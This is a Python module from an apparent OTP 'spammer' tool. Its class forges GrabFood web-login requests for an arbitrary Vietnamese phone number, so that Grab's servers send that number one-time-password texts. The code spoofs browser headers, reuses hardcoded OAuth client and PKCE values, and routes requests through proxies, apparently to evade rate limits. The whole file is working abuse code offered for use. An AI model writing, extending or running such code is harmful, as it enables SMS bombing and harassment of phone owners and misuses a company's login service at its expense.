"""
Grab VN OTP spammer.
Triggers OTP via GrabFood web login flow.
Initiates login → server sends OTP automatically.
"""
import uuid
import httpx
from src.base import BaseSpammer


class GrabSpammer(BaseSpammer):
    name = "Grab"
    country = "VN"

    _LOGIN_URL = "https://partner-api.grab.com/grabid/v1/authnv4/login"
    _HEADERS = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
        "Origin": "https://food.grab.com",
        "Referer": "https://food.grab.com/",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
    }

    @staticmethod
    def _format_phone(phone: str) -> str:
        """Convert 0xxx to 84xxx format (no + prefix)."""
        if phone.startswith("+84"):
            return phone[1:]
        if phone.startswith("0"):
            return "84" + phone[1:]
        return phone

    def send(self, phone: str) -> bool:
        formatted = self._format_phone(phone)
        session_id = str(uuid.uuid4())
        ctx_id = uuid.uuid4().hex
        request_id = str(uuid.uuid4())

        payload = {
            "challengeSessionID": session_id,
            "accountIdentifier": formatted,
            "accountIdentifierType": "PHONE",
            "serviceID": "PASSENGER",
            "redirect": (
                "https://partner-api.grab.com/grabid/v1/oauth2/authorize"
                f"?acr_values=service%3APASSENGER consent_ctx%3AcountryCode%3DVN"
                f"&client_id=4ddf78ade8324462988fec5bfc5874c2"
                f"&ctx_id={ctx_id}"
                f"&code_challenge=PjBYPWr80RZi0qyew99faid40Oa35YhAkqKYQbmFtoI"
                f"&code_challenge_method=S256"
                f"&nonce=uBgvEbvRwNZ5TTVi"
                f"&redirect_uri=https%3A%2F%2Ffood.grab.com%2Fauth%2Fcallback"
                f"&response_type=code"
                f"&scope=openid profile.read foodweb.order foodweb.rewards"
                f" foodweb.get_enterprise_profile paysdk.pm.list"
                f"&state=0aya8LO"
                f"&request_id={request_id}"
                f"&user_selection_done=true&remember_me=true"
            ),
            "metadataType": "PAX_WEBLOGIN",
            "metadata": {
                "ctxId": ctx_id,
                "clientId": "4ddf78ade8324462988fec5bfc5874c2",
                "jwtTxID": None,
                "ssoValidityInSecs": "5184000",
            },
        }
        try:
            with httpx.Client(timeout=15, proxy=self.get_proxy_url()) as client:
                r = client.post(self._LOGIN_URL, json=payload, headers=self._HEADERS)
                return r.status_code == 200
        except Exception:
            return False
